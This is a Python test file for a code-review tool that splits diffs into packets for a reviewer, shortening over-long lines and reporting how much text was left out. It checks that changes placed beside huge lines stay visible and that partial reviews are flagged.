def test_a_hand_written_long_line_is_whole_whatever_lies_beside_it(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    _, after, added = long_change()
    # beside it: five one-line files and, in a file of its own kind, a line, of which no packet
    # could hold one
    data = {f"data/d{i}.json": f'{{"v": "{numbered(70_000, "abcde"[i])}"}}' for i in range(5)}
    image = f"<img src='data:{numbered(200_000, '/')}'>"
    page = "<html>\n%s<p>x</p>\n</html>\n"
    commit(repo["repo"], {"app.py": "import os\n", "page.html": page % ""})
    check = "def test_page():\n    assert open('page.html').read()\n"
    files = {name: f"{line}\n" for name, line in data.items()} | {
        "app.py": after["app.py"],
        "page.html": page % f"<script>{added}</script>\n{image}\n",
        "test_page.py": check,
    }
    write_round(tmp_path, files)
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    # one packet: the lines a person wrote are whole in it, and only the lines that no packet
    # could hold are their start and their end
    (packet,) = [c["prompt"] for c in calls(repo) if c["role"] == "reviewer"]
    assert f"\n+{added}\n" in packet and f"\n+<script>{added}</script>\n" in packet
    assert packet.count(PAYLOAD) == 2 and "[diff truncated" not in packet
    for line in (*data.values(), image):
        assert f"\n+{cut(line)}\n" in packet
    hidden = sum(len(line) - 2400 for line in (*data.values(), image))
    assert hidden == 5 * 67_609 + 197_617
    # the review is whole for that, and what it was not shown is counted where a developer
    # reads the result
    assert result["review"] == "APPROVE" and result["status"] == "approved"
    assert "review_partial" not in codes(result)
    (note,) = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note == (
        f"the diff: 6 line(s) over 2000 characters shortened, {hidden} {HIDDEN}, in "
        + ", ".join(f"{name} (1)" for name in (*data, "page.html"))
    )
    assert f"\nnote: review_long_lines ({note[:200]}): Lines too long to read" in compact(result)
    assert long_line_rows(result) == [f"review long lines · {note}"]
    (stage,) = stages(result)
    assert stage["diff_long_lines"] == dict.fromkeys((*data, "page.html"), 1)
    assert (stage["diff_long_hidden"], stage["diff_truncated"]) == (hidden, 0)


def test_long_lines_shown_whole_that_are_too_many_are_batched_and_cut_as_any_diff(repo):  # noqa: F811
    root = repo["repo"]
    # one-line files that each fit a packet, though they are over half of one: nothing is left
    # out of them, so they take the batches their size takes
    rows = {f"row{i}.txt": numbered(45_000, "abcd"[i]) for i in range(4)}
    assert all(BOUND < len(row) < LIMIT for row in rows.values())
    base, head = commit(root, {name: f"{row}\n" for name, row in rows.items()})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [[name] for name in rows]
    for paths, text in batches:
        assert text.startswith("Whole change summary:\n")
        assert text.endswith(f"\n\n{raw(root, base, head, *paths)}")
    assert complete and size == dict(
        chars=len(raw(root, base, head, *rows)), truncated=0, omitted=0
    )
    # 200 such lines in one file are more than a batch holds: the diff is cut, and partial
    table = [numbered(2400, chr(ord("a") + i % 26)) for i in range(200)]
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in table)})
    plain = raw(root, base, head, "table.txt")
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert not complete and paths == ["table.txt"]
    assert size == dict(chars=len(plain), truncated=1, omitted=0)
    assert plain[:50_000] in text and text.endswith("\n[diff truncated: the rest was not shown]\n")
    assert capture.review_diff(root, base, head) == (
        f"{plain[: capture.DIFF_LIMIT]}\n[diff truncated: the rest was not shown]\n",
        False,
    )


def test_a_change_still_too_large_after_shortening_is_still_partial(repo):  # noqa: F811
    root = repo["repo"]
    rows = [numbered(61_000, chr(ord("a") + i)) for i in range(30)]
    assert all(len(row) > LIMIT for row in rows)
    base, head = commit(root, {"table.txt": "".join(f"{row}\n" for row in rows)})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    # each of the 30 lines keeps 2400 characters and a count, which is more than a batch holds
    assert not complete and paths == ["table.txt"]
    assert size["long_lines"] == {"table.txt": 30} and size["long_hidden"] == 30 * 58_600
    assert (size["truncated"], size["omitted"]) == (1, 0)
    assert capture.DIFF_LIMIT < size["chars"] < 2 * capture.DIFF_LIMIT
    assert f"\n+{cut(rows[0])}\n" in text
    assert text.endswith("\n[diff truncated: the rest was not shown]\n")
    assert capture.review_diff(root, base, head)[1] is False


def partly_shown():
    """(before, after): a file of ordinary lines over the limit, a long line edited at its end
    and a long line added."""
    row = numbered(2400, "a")
    before = {"one.txt": f"{row}\n"}
    after = tables(rates=4000) | {"one.txt": f"{row[:-1]}!\n", "two.txt": f"{row}\n"}
    return before, after, row


def test_a_file_of_ordinary_lines_over_the_limit_is_cut_beside_a_shortened_line(repo):  # noqa: F811
    root = repo["repo"]
    before, after, row = partly_shown()
    commit(root, before)
    base, head = commit(root, after)
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["rates.py"], ["one.txt", "two.txt"]]
    assert not complete and size["truncated"] == 1
    assert batches[0][1].endswith("\n[diff truncated: the rest was not shown]\n")
    lead = left_out(2199)
    assert f"\n-{lead}{row[2199:]}\n+{lead}{row[2199:-1]}!\n" in batches[1][1]
    # the added line is all change and under the bound: it is whole
    assert batches[1][1].endswith(f"\n+{row}\n")
    assert (size["long_lines"], size["long_hidden"]) == ({"one.txt": 2}, 0)


def test_the_note_of_a_review_that_was_cut_speaks_of_the_lines_that_were_shown(
    repo,  # noqa: F811
    monkeypatch,
    tmp_path,
):
    before, after, _ = partly_shown()
    commit(repo["repo"], before)
    check = "import rates\n\n\ndef test_rows():\n    assert rates.ROWS\n"
    write_round(tmp_path, after | {"test_tables.py": check})
    monkeypatch.setenv("FAKE_SCENARIO", "rounds")
    monkeypatch.setenv("FAKE_ROUNDS", str(tmp_path / "rounds"))
    result = execute(repo)[2].execute()
    assert result["status"] == "needs_attention" and "review_partial" in codes(result)
    (note,) = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    assert note == (
        "the diff: 2 line(s) over 2000 characters shortened, only unchanged text left out of the "
        "ones shown, in one.txt (2)"
    )


def test_long_lines_of_a_file_in_no_batch_are_not_reported_as_shown(repo):  # noqa: F811
    root = repo["repo"]
    row = numbered(6000, ",")
    commit(root, {"z.html": f"{row}X{row}\n"})
    modules = tables(**{f"m{i}": 4000 for i in range(5)})
    base, head = commit(root, modules | {"z.html": f"{row}Y{row}\n"})
    size = {}
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["m0.py"], ["m1.py"], ["m2.py"], ["m3.py"]]
    assert not complete and (size["truncated"], size["omitted"]) == (4, 2)
    assert "long_lines" not in size and "long_hidden" not in size
    # a batch holds a file with a long line, and a file in no batch has a long line with no
    # other side that could not be shown whole: only what the batch holds is counted
    commit(root, {"a.py": f'A = "{row}X{row}"\n'})
    modules = tables(**{f"n{i}": 4000 for i in range(3)})
    lone = {"z.html": f"{numbered(70_000, ';')}\n"}
    base, head = commit(root, modules | lone | {"a.py": f'A = "{row}Y{row}"\n'})
    batches, complete = capture.review_diff_batches(root, base, head, size=size)
    assert [paths for paths, _ in batches] == [["a.py"], ["n0.py"], ["n1.py"], ["n2.py"]]
    assert f"\n-{left_out(5805)}{row[-200:]}X{row[:200]}{left_out(5801)}\n" in batches[0][1]
    assert not complete and (size["truncated"], size["omitted"]) == (3, 1)
    assert (size["long_lines"], size["long_hidden"]) == ({"a.py": 2}, 0)
    # the same line is counted where it is shown: in the diff that takes the file away again
    capture.review_diff_batches(root, *commit(root, {}, ["z.html"]), size=size)
    assert (size["long_lines"], size["long_hidden"]) == ({"z.html": 1}, 70_000 - 2400)


def test_a_moved_file_with_a_long_line_is_still_shown_as_a_move_with_its_edit(repo):  # noqa: F811
    root = repo["repo"]
    start, end = numbered(40_000, ","), numbered(40_000, ";")
    commit(root, {"old/page.html": f"<head>\n{start}one{end}\n<foot>\n"})
    (root / "new").mkdir()
    capture.git(root, "mv", "old/page.html", "new/page.html")
    base, head = commit(root, {"new/page.html": f"<head>\n{start}two{end}\n<foot>\n"})
    size = {}
    ((paths, text),), complete = capture.review_diff_batches(root, base, head, size=size)
    assert complete and paths == ["new/page.html"] and size["long_lines"] == {"new/page.html": 2}
    assert "\nrename from old/page.html\nrename to new/page.html\n" in text
    around = f"{left_out(39_800)}{start[-200:]}%s{end[:200]}"
    assert f"\n <head>\n-{around % 'one'}{left_out(39_800)}\n" in text
    assert f"\n+{around % 'two'}{left_out(39_800)}\n <foot>\n" in text


def test_the_recheck_of_a_correction_shows_its_long_lines_the_same_way(corrected):  # noqa: F811
    start, end = numbered(50_000, ","), numbered(50_000, ";")
    first, second = f"{start}<b>old</b>{end}", f"{start}<b>new and longer</b>{end}"
    result, rechecks = corrected(
        tables(rates=2) | {"page.html": f"{first}\n"}, {"page.html": f"{second}\n"}
    )
    # the change was reviewed whole, so the recheck is of the correction alone, in one packet
    assert result["rounds"] == 2 and sorted(rechecks) == [(0, 0)]
    shown = correction(rechecks[0, 0])
    lead, tail = left_out(49_803), left_out(49_804)
    around = f"{lead}{start[-197:]}<b>%s</b>{end[:196]}{tail}"
    assert f"\n@@ -1 +1 @@\n-{around % 'old'}\n+{around % 'new and longer'}\n" in shown
    assert "[diff truncated" not in shown and "## Diff" not in rechecks[0, 0]
    assert result["status"] == "approved" and "review_partial" not in codes(result)
    details = [n["detail"] for n in result["notes"] if n["code"] == "review_long_lines"]
    # the added line is too large for any packet: what the first review was not shown of it is
    # counted, in the result, in the developer's line and in the diagram
    assert len(first) == 100_010 > LIMIT
    assert details == [
        f"the diff: 1 line(s) over 2000 characters shortened, 97610 {HIDDEN}, in page.html (1)",
        "the correction: 2 line(s) over 2000 characters shortened, nothing of the change hidden "
        "(only unchanged text was left out), in page.html (2)",
    ]
    for detail in details:
        assert f"\nnote: review_long_lines ({detail}): Lines too long to read" in compact(result)
    assert long_line_rows(result) == [f"review long lines · {details[0]}"]
    review, recheck = stages(result)
    assert (review["diff_long_lines"], review["diff_long_hidden"]) == ({"page.html": 1}, 97_610)
    assert recheck["recheck"] and recheck["correction_truncated"] == 0
    assert recheck["correction_long_lines"] == {"page.html": 2}
    assert recheck["correction_long_hidden"] == 0 and "diff_long_lines" not in recheck
